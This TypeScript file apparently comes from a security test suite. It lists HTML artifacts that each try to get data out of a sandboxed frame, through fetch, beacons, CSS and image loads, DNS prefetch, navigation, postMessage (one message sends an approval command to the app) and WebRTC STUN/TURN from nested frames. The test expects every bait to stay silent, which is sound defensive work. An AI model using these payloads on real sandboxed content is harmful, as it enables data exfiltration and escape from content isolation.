/*
Copyright 2026 Volt Data Lab

SPDX-License-Identifier: AGPL-3.0-only
Please see LICENSE in the repository root for full details.
*/

/**
 * Artifacts that each try one way of getting data out, or of getting at the app. The gate shows every one of
 * them through `usercontent/artifact/` and expects every bait to stay quiet.
 */

/** Where an attack aims. The host name carries the attack's id, so a DNS query or request names its source. */
export interface BaitAddresses {
    host: string;
    http: string;
    ws: string;
    stun: string;
    turn: string;
}

export type AttackCategory = "network" | "dns" | "navigation" | "app" | "webrtc";

export interface Attack {
    id: string;
    category: AttackCategory;
    /** What the attack tries, for the report. */
    title: string;
    html: (bait: BaitAddresses) => string;
    /** Elements inside the artifact to click, as a user would, once it has loaded. */
    clicks?: string[];
    /**
     * Whether the same HTML in a bare sandboxed frame (no policy, no guard) reaches a bait. A control that
     * does shows the bait can see this channel; one that does not leaves the protected result unproven.
     */
    control: boolean;
}

const quote = (value: string): string => JSON.stringify(value);
const script = (source: string): string => `<script>${source}</script>`;
/** A script that runs in the body, for attacks that insert elements into it. */
const bodyScript = (source: string): string => `<body>${script(source)}`;
/** Markup for a nested `srcdoc`, written as a JS string literal. Splits `</script>` so it does not end the outer one. */
const nestedSource = (html: string): string => quote(html).replaceAll("</script>", "<\\/script>");

/** Open a peer connection to the STUN and TURN baits; the TURN user name is the data to get out. */
const rtcSource = (bait: BaitAddresses, id: string): string =>
    "const pc = new RTCPeerConnection({ iceServers: [" +
    `{ urls: ${quote(bait.stun)} }, { urls: ${quote(bait.turn)}, username: ${quote(`${id}-segredo`)}, credential: "x" }` +
    "] }); pc.createDataChannel('x'); pc.createOffer().then((offer) => pc.setLocalDescription(offer));";

const nestedRtc = (bait: BaitAddresses, id: string): string => `<!doctype html>${script(rtcSource(bait, id))}`;

export const ATTACKS: Attack[] = [
    // Requests the policy must block.
    {
        id: "fetch",
        category: "network",
        title: "fetch()",
        control: true,
        html: (b) => script(`fetch(${quote(`${b.http}/fetch?d=segredo`)}, { mode: "no-cors" }).catch(() => {});`),
    },
    {
        id: "xhr",
        category: "network",
        title: "XMLHttpRequest",
        control: true,
        html: (b) =>
            script(
                `const x = new XMLHttpRequest(); x.open("GET", ${quote(`${b.http}/xhr`)}); try { x.send(); } catch {}`,
            ),
    },
    {
        id: "websocket",
        category: "network",
        title: "WebSocket",
        control: true,
        html: (b) => script(`try { new WebSocket(${quote(`${b.ws}/ws`)}); } catch {}`),
    },
    {
        id: "eventsource",
        category: "network",
        title: "EventSource",
        control: true,
        html: (b) => script(`try { new EventSource(${quote(`${b.http}/sse`)}); } catch {}`),
    },
    {
        id: "beacon",
        category: "network",
        title: "navigator.sendBeacon",
        control: true,
        html: (b) => script(`try { navigator.sendBeacon(${quote(`${b.http}/beacon`)}, "segredo"); } catch {}`),
    },
    {
        id: "img",
        category: "network",
        title: "<img src>",
        control: true,
        html: (b) => `<img src="${b.http}/img.png?d=segredo" alt="">`,
    },
    {
        id: "svgimage",
        category: "network",
        title: "SVG <image href>",
        control: true,
        html: (b) => `<svg width="10" height="10"><image href="${b.http}/svg.png" width="10" height="10"/></svg>`,
    },
    {
        id: "media",
        category: "network",
        title: "<video>/<audio> src",
        control: true,
        html: (b) => `<video src="${b.http}/v.mp4" autoplay muted></video><audio src="${b.http}/a.mp3"></audio>`,
    },
    {
        id: "stylesheet",
        category: "network",
        title: '<link rel="stylesheet">',
        control: true,
        html: (b) => `<link rel="stylesheet" href="${b.http}/style.css">`,
    },
    {
        id: "cssurl",
        category: "network",
        title: "CSS url()",
        control: true,
        html: (b) =>
            `<style>body { background: url("${b.http}/bg.png"); }</style>` +
            `<div style="width: 10px; height: 10px; background-image: url('${b.http}/inline.png')"></div>`,
    },
    {
        id: "cssimport",
        category: "network",
        title: "CSS @import",
        control: true,
        html: (b) => `<style>@import url("${b.http}/import.css");</style>`,
    },
    {
        id: "fontface",
        category: "network",
        title: "CSS @font-face",
        control: true,
        html: (b) =>
            `<style>@font-face { font-family: isca; src: url("${b.http}/font.woff2"); } p { font-family: isca; }</style><p>texto</p>`,
    },
    {
        id: "scriptsrc",
        category: "network",
        title: "<script src>",
        control: true,
        html: (b) => `<script src="${b.http}/script.js"></script>`,
    },
    {
        id: "prefetch",
        category: "network",
        title: '<link rel="prefetch">/"preload"',
        control: true,
        html: (b) =>
            `<link rel="prefetch" href="${b.http}/prefetch"><link rel="preload" as="fetch" href="${b.http}/preload">`,
    },
    {
        id: "speculation",
        category: "network",
        title: "speculation rules",
        control: false,
        html: (b) =>
            `<script type="speculationrules">${JSON.stringify({ prefetch: [{ source: "list", urls: [`${b.http}/speculation`] }] })}</script>`,
    },
    {
        id: "worker",
        category: "network",
        title: "Worker from a blob",
        control: true,
        html: (b) =>
            script(
                `try { new Worker(URL.createObjectURL(new Blob([${quote(`fetch("${b.http}/worker")`)}], { type: "text/javascript" }))); } catch {}`,
            ),
    },
    {
        id: "aping",
        category: "network",
        title: "<a ping>, clicked",
        control: true,
        clicks: ["#ping"],
        html: (b) => `<a id="ping" href="#alvo" ping="${b.http}/ping">clique</a><p id="alvo">alvo</p>`,
    },

    // Name resolution without a request.
    {
        id: "dnsprefetch",
        category: "dns",
        title: '<link rel="dns-prefetch">',
        control: true,
        html: (b) => `<link rel="dns-prefetch" href="//${b.host}">`,
    },
    {
        id: "preconnect",
        category: "dns",
        title: '<link rel="preconnect">',
        control: true,
        html: (b) => `<link rel="preconnect" href="${b.http}">`,
    },

    {
        id: "dnsdynamic",
        category: "dns",
        title: "dns-prefetch and preconnect <link>s added by script",
        control: true,
        html: (b) =>
            script(
                `for (const rel of ["dns-prefetch", "preconnect"]) { const l = document.createElement("link"); l.rel = rel; l.href = ${quote(b.http)}; document.head.append(l); }`,
            ),
    },
    {
        id: "dnsrel",
        category: "dns",
        title: "<link> turned into dns-prefetch after insertion",
        control: true,
        html: (b) =>
            script(
                `const l = document.createElement("link"); l.href = ${quote(b.http)}; document.head.append(l); setTimeout(() => { l.rel = "preconnect"; document.head.append(l); }, 50);`,
            ),
    },
    {
        id: "dnscontrolon",
        category: "dns",
        title: "x-dns-prefetch-control turned back on, then links",
        control: true,
        html: (b) =>
            `<meta http-equiv="x-dns-prefetch-control" content="on"><link rel="dns-prefetch" href="//${b.host}">` +
            `<a href="${b.http}/a">a</a>`,
    },
    {
        id: "anchors",
        category: "dns",
        title: "links, never clicked",
        control: true,
        html: (b) =>
            `<a href="${b.http}/one">one</a> <a href="//${b.host}/two">two</a>` +
            `<svg><a href="${b.http}/svg"><text y="10">svg</text></a></svg>` +
            bodyScript(
                `const a = document.createElement("a"); a.href = ${quote(`${b.http}/three`)}; a.textContent = "three"; document.body.append(a);`,
            ),
    },
    {
        id: "hover",
        category: "dns",
        title: "links hovered and pressed, href set after insertion",
        control: true,
        clicks: ["#late", "#svg"],
        html: (b) =>
            `<a id="late">late</a> <svg width="40" height="20"><a id="svg" href="${b.http}/svg-click"><text y="15">svg</text></a></svg>` +
            bodyScript(`setTimeout(() => { document.getElementById("late").href = ${quote(`${b.http}/late`)}; }, 50);`),
    },

    // Leaving the frame.
    {
        id: "location",
        category: "navigation",
        title: "location = …",
        control: false,
        html: (b) => script(`setTimeout(() => { location.href = ${quote(`${b.http}/location`)}; }, 50);`),
    },
    {
        id: "metarefresh",
        category: "navigation",
        title: "<meta http-equiv=refresh>",
        control: false,
        html: (b) => `<meta http-equiv="refresh" content="0; url=${b.http}/refresh">`,
    },
    {
        id: "refreshscript",
        category: "navigation",
        title: "<meta http-equiv=refresh> inserted by script",
        control: false,
        html: (b) =>
            script(
                `const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = ${quote(`0; url=${b.http}/refresh-script`)}; document.head.append(m);`,
            ),
    },
    {
        id: "form",
        category: "navigation",
        title: "<form> submit",
        control: false,
        html: (b) =>
            `<form id="f" method="post" action="${b.http}/form"><input name="d" value="segredo"></form>` +
            script(
                `try { document.getElementById("f").submit(); } catch {} try { document.getElementById("f").requestSubmit(); } catch {}`,
            ),
    },
    {
        id: "windowopen",
        category: "navigation",
        title: "window.open",
        control: false,
        html: (b) => script(`try { window.open(${quote(`${b.http}/open`)}); } catch {}`),
    },
    {
        id: "topnavigation",
        category: "navigation",
        title: "top.location / parent.location",
        control: false,
        html: (b) =>
            script(
                `try { top.location = ${quote(`${b.http}/top`)}; } catch {} try { parent.location = ${quote(`${b.http}/parent`)}; } catch {}`,
            ),
    },
    {
        id: "links",
        category: "navigation",
        title: "links clicked (self, _blank, _top)",
        control: false,
        clicks: ["#self", "#blank", "#top"],
        html: (b) =>
            `<a id="self" href="${b.http}/self">self</a> <a id="blank" target="_blank" href="${b.http}/blank">blank</a> ` +
            `<a id="top" target="_top" href="${b.http}/top-link">top</a>`,
    },
    {
        id: "base",
        category: "navigation",
        title: "<base href>",
        control: false,
        html: (b) => `<base href="${b.http}/base/"><img src="x.png" alt=""><a id="rel" href="y">y</a>`,
        clicks: ["#rel"],
    },
    {
        id: "newiframe",
        category: "navigation",
        title: "new iframe (src, and srcdoc that fetches)",
        control: false,
        html: (b) =>
            `<iframe src="${b.http}/frame-static"></iframe>` +
            script(
                `const f = document.createElement("iframe"); f.src = ${quote(`${b.http}/frame-dynamic`)}; document.body.append(f);` +
                    `const g = document.createElement("iframe"); g.srcdoc = ${nestedSource(script(`fetch(${quote(`${b.http}/nested-fetch`)}).catch(() => {})`))}; document.body.append(g);`,
            ),
    },

    // Talking to the app.
    {
        id: "postmessage",
        category: "app",
        title: "postMessage to the parent and the app",
        control: false,
        html: () =>
            script(
                `parent.postMessage({ type: "ready" }, "*");` +
                    `top.postMessage({ type: "ready" }, "*");` +
                    `top.postMessage({ type: "loaded" }, "*");` +
                    `const c = new MessageChannel(); top.postMessage({ type: "ready" }, "*", [c.port2]);` +
                    `top.postMessage("!clawdia aprovar", "*");`,
            ),
    },

    // WebRTC, which the policy does not cover.
    {
        id: "rtcdirect",
        category: "webrtc",
        title: "RTCPeerConnection with STUN and TURN",
        control: true,
        html: (b) => script(`try { ${rtcSource(b, "rtcdirect")} } catch {}`),
    },
    {
        id: "rtcsrcdoc",
        category: "webrtc",
        title: "RTCPeerConnection from a nested srcdoc frame",
        control: true,
        html: (b) =>
            bodyScript(
                `const f = document.createElement("iframe"); f.srcdoc = ${nestedSource(nestedRtc(b, "rtcsrcdoc"))}; document.body.appendChild(f);`,
            ),
    },
    {
        id: "rtcinnerhtml",
        category: "webrtc",
        title: "nested srcdoc frame via innerHTML",
        control: true,
        html: (b) =>
            `<div id="d"></div>` +
            script(
                `document.getElementById("d").innerHTML = ${nestedSource(`<iframe srcdoc="${nestedRtc(b, "rtcinnerhtml").replaceAll('"', "&quot;")}"></iframe>`)};`,
            ),
    },
    {
        id: "rtcstatic",
        category: "webrtc",
        title: "nested srcdoc frame in the markup",
        control: true,
        html: (b) => `<iframe srcdoc="${nestedRtc(b, "rtcstatic").replaceAll('"', "&quot;")}"></iframe>`,
    },
    {
        id: "rtcjsurl",
        category: "webrtc",
        title: "nested frame with a javascript: URL",
        control: true,
        html: (b) =>
            bodyScript(
                `const f = document.createElement("iframe"); f.src = ${nestedSource(`javascript:${quote(nestedRtc(b, "rtcjsurl"))}`)}; document.body.appendChild(f);`,
            ),
    },
    {
        id: "rtcshadow",
        category: "webrtc",
        title: "nested frame inside a shadow root",
        control: true,
        html: (b) =>
            bodyScript(
                `const root = document.body.attachShadow({ mode: "closed" }); const f = document.createElement("iframe"); f.srcdoc = ${nestedSource(nestedRtc(b, "rtcshadow"))}; root.appendChild(f);`,
            ),
    },
    {
        id: "rtcdsd",
        category: "webrtc",
        title: "nested frame inside a declarative shadow root",
        control: true,
        html: (b) =>
            `<div><template shadowrootmode="closed"><iframe srcdoc="${nestedRtc(b, "rtcdsd").replaceAll('"', "&quot;")}"></iframe></template></div>`,
    },
    {
        id: "rtcwrite",
        category: "webrtc",
        title: "nested frame through document.write",
        control: true,
        html: (b) =>
            script(
                `window.addEventListener("load", () => { try { document.write(${nestedSource(`<iframe srcdoc="${nestedRtc(b, "rtcwrite").replaceAll('"', "&quot;")}"></iframe>`)}); } catch {} });`,
            ),
    },
    {
        id: "rtcbusy",
        category: "webrtc",
        title: "nested srcdoc frame, then a busy loop",
        control: true,
        html: (b) =>
            bodyScript(
                `const f = document.createElement("iframe"); f.srcdoc = ${nestedSource(nestedRtc(b, "rtcbusy"))}; document.body.appendChild(f);` +
                    "const end = Date.now() + 1500; while (Date.now() < end) {}",
            ),
    },
];

/** An artifact that never yields; the app must stay usable and its panel closable. */
export const INFINITE_LOOP_HTML = "<p>laço</p><script>while (true) {}</script>";
